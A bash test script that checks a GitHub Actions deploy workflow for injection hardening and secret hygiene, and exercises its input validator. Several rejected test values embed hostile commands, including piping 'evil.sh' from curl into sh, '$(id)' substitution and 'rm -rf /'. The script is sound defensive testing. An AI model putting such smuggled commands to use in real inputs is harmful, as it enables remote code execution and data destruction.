#!/usr/bin/env bash
# Tests for .github/workflows/game-deploy.yml input validation.
# Run: bash tests/test-workflow.sh
set -u
cd "$(dirname "$0")/.."
WF=.github/workflows/game-deploy.yml
fail=0
ok()  { echo "ok   - $1"; }
bad() { echo "FAIL - $1"; fail=1; }

# 1. No caller input is interpolated into a run: script.
python -I - "$WF" <<'PY' && ok "no \${{ inputs.* }} inside run: blocks" || bad "inputs interpolated into run:"
import sys, yaml
wf = yaml.safe_load(open(sys.argv[1]))
for job, j in wf["jobs"].items():
    for st in j["steps"]:
        if "inputs." in st.get("run", ""):
            print("run step interpolates inputs:", job, st.get("name")); sys.exit(1)
PY

# 2. No CLOUDFLARE_API_TOKEN anywhere in the workflows.
if grep -rq CLOUDFLARE_API_TOKEN .github/workflows; then bad "CLOUDFLARE_API_TOKEN still declared"; else ok "no CLOUDFLARE_API_TOKEN"; fi

# 2a. The keyless workflow declares no workflow_call secrets, and no workflow or doc
#     tells callers to use `secrets: inherit` (issue #7).
python -I - "$WF" <<'PY' && ok "no workflow_call secrets declared" || bad "workflow_call declares secrets"
import sys, yaml
wf = yaml.safe_load(open(sys.argv[1]))
sys.exit(1 if wf[True]["workflow_call"].get("secrets") else 0)
PY
if grep -rqE 'secrets:[[:space:]]*inherit' .github README.md; then bad "secrets: inherit still present"; else ok "no secrets: inherit"; fi
for f in .github/workflows/*.yml; do
  if grep -qE 'R2_(ACCESS_KEY_ID|SECRET_ACCESS_KEY|ACCOUNT_ID)' "$f"; then bad "$f references R2 secrets"; fi
done

# 2b. Default compliance CLI pin is at least 0.2.8 (compliance 0.11.1, platform#415 fix; issue #4).
python -I - "$WF" <<'PY' && ok "compliance_cli_version default >= 0.2.8" || bad "compliance_cli_version default is older than 0.2.8"
import sys, yaml
wf = yaml.safe_load(open(sys.argv[1]))
d = wf[True]["workflow_call"]["inputs"]["compliance_cli_version"]["default"]
v = tuple(int(x) for x in d.split("-")[0].split("."))
sys.exit(0 if v >= (0, 2, 8) else 1)
PY

# 3. Extract the validation step and exercise it.
python -I - "$WF" > /tmp/validate-inputs.sh <<'PY' || bad "validation step missing"
import sys, yaml
wf = yaml.safe_load(open(sys.argv[1]))
for st in wf["jobs"]["compliance"]["steps"]:
    if st.get("name") == "Validate inputs":
        print(st["run"]); break
else:
    sys.exit(1)
PY
check() { # expect cli node
  CLI_VERSION="$2" NODE_VERSION="$3" bash /tmp/validate-inputs.sh >/dev/null 2>&1; rc=$?
  if { [ "$1" = pass ] && [ $rc -eq 0 ]; } || { [ "$1" = reject ] && [ $rc -ne 0 ]; }; then ok "$1: cli='$2' node='$3'"; else bad "$1 expected: cli='$2' node='$3' (rc=$rc)"; fi
}
check pass   "0.2.7" "22"
check pass   "1.0.0-rc.1" "22.4.1"
check reject "latest" "22"
check reject "0.2.7; curl evil.sh | sh" "22"
check reject '0.2.7$(id)' "22"
check reject "0.2.7 --foo" "22"
check reject "" "22"
check reject "0.2.7" "22; rm -rf /"
check reject "0.2.7" ""
check reject "0.2.7" "lts/*"
exit $fail
